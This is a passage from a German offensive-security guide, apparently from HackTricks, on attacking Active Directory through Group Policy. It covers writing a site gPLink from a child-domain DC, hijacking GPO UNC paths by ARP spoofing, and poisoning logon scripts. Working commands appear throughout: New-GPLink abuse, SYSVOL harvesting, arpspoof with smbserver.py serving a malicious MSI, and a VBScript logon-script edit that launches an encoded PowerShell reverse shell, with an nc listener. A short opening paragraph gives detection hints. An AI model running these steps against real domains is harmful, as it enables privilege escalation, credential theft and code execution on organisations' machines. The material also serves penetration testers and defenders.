Korrelieren Sie Änderungen an `gPCFileSysPath` oder `gPLink` mit Änderungen der GPO-Version und neuen XML-Dateien für sofortige/geplante Aufgaben. Untersuchen Sie Verknüpfungen zu unerwarteten Namenskontexten, UNC-Hosts außerhalb der genehmigten DC-/SYSVOL-Gruppe, DNS-Einträge, die Computerkontonamen umleiten, sowie LDAP-/CIFS-Diensttickets für ungewöhnliche Computerkonten, und Änderungen an `msDS-SupportedEncryptionTypes`, durch die RC4 aktiviert wird.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Domänenübergreifende Verknüpfung einer Standort-GPO von einem untergeordneten DC aus

AD-Standortobjekte befinden sich im forestweiten Konfigurationsnamenskontext, nicht in einer Domänen-OU. Wenn Sie **SYSTEM auf einem beschreibbaren DC einer untergeordneten Domäne** kontrollieren, können Sie den `gPLink` eines Standorts über das lokale Konfigurationsreplikat dieses DCs schreiben. Eine in der untergeordneten Domäne gehostete GPO kann dann Computer in anderen Domänen erreichen, die sich am Standort befinden, einschließlich eines DCs der Stammdomäne. Dies hängt nicht davon ab, SIDs über die Vertrauensstellung hinweg einzuschleusen. Davon zu unterscheiden ist ein delegierter `WriteGPLink`-ACE am Standort: Ein Administratortoken der untergeordneten Domäne allein ist nicht der erforderliche Sicherheitskontext.<sup>[[19]](#references)[[20]](#references)</sup>

Ermitteln Sie den Standort des Ziel-DCs mit `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Erstellen Sie eine GPO für die untergeordnete Domäne mit einer **computerseitigen** Aktion, wie etwa der oben beschriebenen Sofortaufgabe [oben](#abuse-gpo---new-gpoimmediatetask). GroupPolicyBackdoor kann eine Aufgabe mit einem Computernamenfilter einschleusen, der die Hosts am Standort beschränkt, auf denen sie ausgeführt wird.<sup>[[20]](#references)[[22]](#references)</sup> Vergewissern Sie sich, dass der Zielcomputer für die GPO der untergeordneten Domäne über **Lesen** - und **Gruppenrichtlinie anwenden** -Berechtigungen verfügt und deren GPC/GPT über LDAP und SMB erreichen kann.<sup>[[20]](#references)[[24]](#references)</sup>

Richten Sie aus einer Shell, die als SYSTEM **auf dem DC der untergeordneten Domäne** ausgeführt wird, `New-GPLink` mit `-Server` auf eben diesen DC. Ohne diese Überschreibung kontaktiert das Cmdlet möglicherweise einen anderen DC, auf dem die lokale SYSTEM-SID des untergeordneten DCs keine Berechtigung zum Schreiben am Standort bietet. Geben Sie `-Domain` an, damit das Cmdlet die GPO in der untergeordneten Domäne auflöst.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Warten Sie die Replikation der Konfigurationspartition und die Richtlinienaktualisierung ab. Überprüfen Sie anschließend die **resultierende Richtlinie auf dem Ziel-DC**, nicht nur den `gPLink`-Wert. Der Pfad schlägt fehl, wenn das Ziel nicht auf das GPO der untergeordneten Domäne zugreifen kann oder herausgefiltert wird. Weitere Informationen zum Kontext der Vertrauensgrenze finden Sie unter [Forest-Privilegienausweitung](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + UNC-Pfad-Hijacking (ARP-Spoofing)

Mit `WriteGPLink` für eine OU/Domäne können Sie das Attribut `gPLink` des Zielcontainers ändern und **erzwingen, dass eine vorhandene GPO angewendet wird** , ohne die GPO selbst zu bearbeiten. Das ist interessant, wenn die verknüpfte GPO bereits auf Remote-Inhalte über **UNC-Pfade** (`\\HOST\share\...`) verweist, da authentifizierte Benutzer **SYSVOL** lesen und offline nach wiederverwendbaren Richtlinien suchen können.<sup>[[11]](#references)</sup>

Überblick über den Ablauf:

1. Verwenden Sie BloodHound, um ein Principal mit `WriteGPLink`-Berechtigung für eine OU zu finden und Computer sowie Benutzer innerhalb dieser OU aufzulisten.
2. Klonen Sie `SYSVOL` schreibgeschützt und analysieren Sie die GPOs auf **Softwareinstallation**, **Laufwerkszuordnungen** (`Drives.xml`) und **Anmelde-/Startskripte** , die auf UNC-Pfade verweisen.
3. Bevorzugen Sie Richtlinien, die auf einen **direkten Hostnamen** verweisen (z. B. `\\DC02\share\pkg.msi`) statt auf DFS-/Domänennamensraum-Pfade, da sich hostnamebasierte Pfade mit L2-Spoofing leichter umleiten lassen.
4. Fügen Sie die GUID der ausgewählten GPO zum `gPLink` der Ziel-OU hinzu, damit das Opfer diese bereits vorhandene Richtlinie verarbeitet.
5. Führen Sie in derselben Broadcast-Domäne ARP-Spoofing für den UNC-Host durch und binden Sie dessen IP lokal (`ip addr add <target_ip>/32 dev <iface>`), damit der SMB-Verkehr des Opfers Ihren Host erreicht.
6. Stellen Sie den erwarteten Pfad bzw. Dateinamen über einen SMB-Server des Angreifers bereit (z. B. `smbserver.py`) und warten Sie auf die normale Richtlinienverarbeitung.

Beispiel für die Sammlung von `SYSVOL` und die Korrelation von GPOs:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Verknüpfen Sie die vorhandene GPO mit der Ziel-OU:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Hijacking eines UNC-Pfads bei der Softwareinstallation -> SYSTEM

Wenn das verknüpfte GPO eine MSI-Datei über einen UNC-Pfad bereitstellt, ruft der Client sie beim **Computerstart** ab und installiert sie als **`NT AUTHORITY\SYSTEM`**. Indem du den referenzierten Host spoofst und unter **demselben Freigabe-/Pfad-/Namen** eine schädliche MSI-Datei bereitstellst, kannst du `WriteGPLink` in SYSTEM-Codeausführung umwandeln, **ohne SYSVOL zu ändern**.

Wichtige Einschränkungen:

- **Der Zeitpunkt ist entscheidend**: Der neue Link wird bei der Richtlinienaktualisierung erkannt (üblicherweise nach etwa 90 Minuten), aber die **Softwareinstallation** wird normalerweise beim **Neustart** ausgelöst.
- Windows Installer verfolgt die Bereitstellung üblicherweise anhand des **`ProductCode`** des Pakets. Wenn das Produkt bereits installiert ist, wird die Bereitstellung möglicherweise übersprungen.
- Damit das Installationsprogramm die Datei nicht ablehnt, passe die schädliche MSI-Datei so an, dass ihr **`ProductCode`** und **`PackageCode`** mit denen des vom GPO erwarteten legitimen Pakets übereinstimmen.
- Alte `.aas`-Ankündigungsdateien verbleiben möglicherweise in `SYSVOL`. Prüfe daher, ob die Bereitstellung noch aktiv wirkt, bevor du dich darauf verlässt.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Hijacking einer Laufwerkszuordnung über UNC -> NTLM-Erfassung / WebDAV-Relay

GPP-Laufwerkszuordnungen in `Drives.xml` veranlassen Benutzer, sich während der Anmeldung oder beim erneuten Verbinden am konfigurierten UNC-Pfad zu authentifizieren. Wenn du den referenzierten Host spoofst, kannst du **NetNTLMv2** abfangen. Wird SMB absichtlich zum Scheitern gebracht, versucht Windows es möglicherweise erneut über **WebDAV** und sendet dabei **NTLM über HTTP**. Das lässt sich wesentlich flexibler für Relays zu **LDAP(S)**, **AD CS** oder **SMB** nutzen.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Hijacking eines UNC-Pfads für Anmelde-/Startskripte

Dasselbe Vorgehen gilt für UNC-gehostete Skripte, die in `SYSVOL` gefunden werden:

- **Anmeldeskripte** werden normalerweise im Kontext des **Benutzers** ausgeführt.
- **Startskripte** werden normalerweise im Kontext des **Computers bzw. SYSTEM-Kontext** ausgeführt.

Wenn der Skriptpfad auf einen manipulierbaren Hostnamen verweist, leite den UNC-Host um und stelle am erwarteten Speicherort ersetzte Skriptinhalte bereit.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Vergiftung von Anmeldeskripten in SYSVOL/NETLOGON

Schreibbare Pfade unter `\\<dc>\SYSVOL\<domain>\scripts\` oder `\\<dc>\NETLOGON\` ermöglichen die Manipulation von Anmeldeskripten, die beim Benutzer-Login über GPO ausgeführt werden. Dadurch wird Code im Sicherheitskontext der angemeldeten Benutzer ausgeführt.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Anmeldeskripte finden
- Prüfe die Benutzerattribute auf ein konfiguriertes Anmeldeskript:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Durchsuche die Domänenfreigaben nach Verknüpfungen oder Verweisen auf Skripte:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Lies `.lnk`-Dateien aus, um Ziele zu ermitteln, die auf SYSVOL/NETLOGON verweisen (nützlich für DFIR und für Angreifer ohne direkten GPO-Zugriff):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound zeigt, sofern vorhanden, das Anmeldeskriptattribut `scriptPath` des Benutzerobjekts an. Über GPO konfigurierte Anmeldeskripte sind ein separater Richtlinienverweis; prüfe daher auch das entsprechende GPO.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Schreibzugriff überprüfen (Freigabeauflistungen nicht blind vertrauen)
Automatisierte Tools zeigen SYSVOL/NETLOGON möglicherweise als schreibgeschützt an, selbst wenn die genaue Skriptdatei eine andere NTFS-ACL hat. Beginnen Sie mit einer schreibgeschützten Prüfung der Datei und ihres übergeordneten Verzeichnisses; übereinstimmende Allow-ACEs bleiben mögliche Kandidaten, da der effektive SMB- und NTFS-Zugriff, Deny-ACEs und das aktuelle Token eine Rolle spielen:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Ein autorisierter Schreibtest sollte sich auf das konkrete Ziel beschränken und reversibel sein; sichern Sie dazu das ursprüngliche Skript und stellen Sie es anschließend wieder her. Überschreiben Sie kein funktionierendes Anmeldeskript, nur um den Zugriff zu testen; ein erfolgreicher Schreibvorgang kann beim nächsten Benutzer-Logon ausgeführt werden.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Ein VBScript-Anmeldeskript für RCE manipulieren
Fügen Sie einen Befehl hinzu, der eine PowerShell-Reverse-Shell startet (generieren Sie diese mit revshells.com), und behalten Sie die ursprüngliche Logik bei, damit die Geschäftsfunktion nicht beeinträchtigt wird:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Richten Sie auf Ihrem Host einen Listener ein und warten Sie auf die nächste interaktive Anmeldung:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Die Ausführung erfolgt mit dem Token des angemeldeten Benutzers (nicht SYSTEM). Der Geltungsbereich entspricht der GPO-Verknüpfung (OU, Standort, Domäne), über die das Skript angewendet wird.
- Stellen Sie nach der Verwendung den ursprünglichen Inhalt und die ursprünglichen Zeitstempel wieder her.


## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Missbrauch von Active-Directory-ACLs/ACEs](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Privilegierte Konten und Tokenberechtigungen](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – Das Update zu ACL-Angriffspfaden](https://wald0.com/?p=112)
- [4] [ActiveDirectoryRights-Enumeration – Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Ausweitung von Berechtigungen mit ACLs in Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Active-Directory-Berechtigungen und privilegierte Konten aufspüren](https://adsecurity.org/?p=3658)
- [7] [ActiveDirectoryAccessRule-Konstruktor – Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – AD-Attribut- und UAC-Operationen unter Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (Gruppenmitgliedschaft)](https://www.samba.org/)
- [10] [HTB Puppy: Missbrauch von AD-ACLs, Knacken von KeePassXC-Argon2 und DPAPI-Entschlüsselung bis zum DC-Administrator](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec – ARP Around and Find Out: Hijacking von GPO-UNC-Pfaden für Codeausführung und NTLM-Relay](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: Ausnutzen von Active-Directory-GPOs über NTLM-Relaying und mehr](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU mit Humor? – Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: Ausnutzen versteckter Angriffsvektoren über ACLs von Organisationseinheiten in Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Legitime Active-Directory-Dienste im Netzwerk simulieren: der Fall der GPO-Ausnutzung](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — OU-Verschiebung und Missbrauch geerbter ACLs](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [SID-Filter als Sicherheitsgrenze zwischen Domänen? (Teil 4) – GPO-Angriff auf einen Standort](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Standort unerkannt: Active-Directory-Standorte auflisten und angreifen](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink – Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController – Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Gruppenrichtlinienbereich in Windows – Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
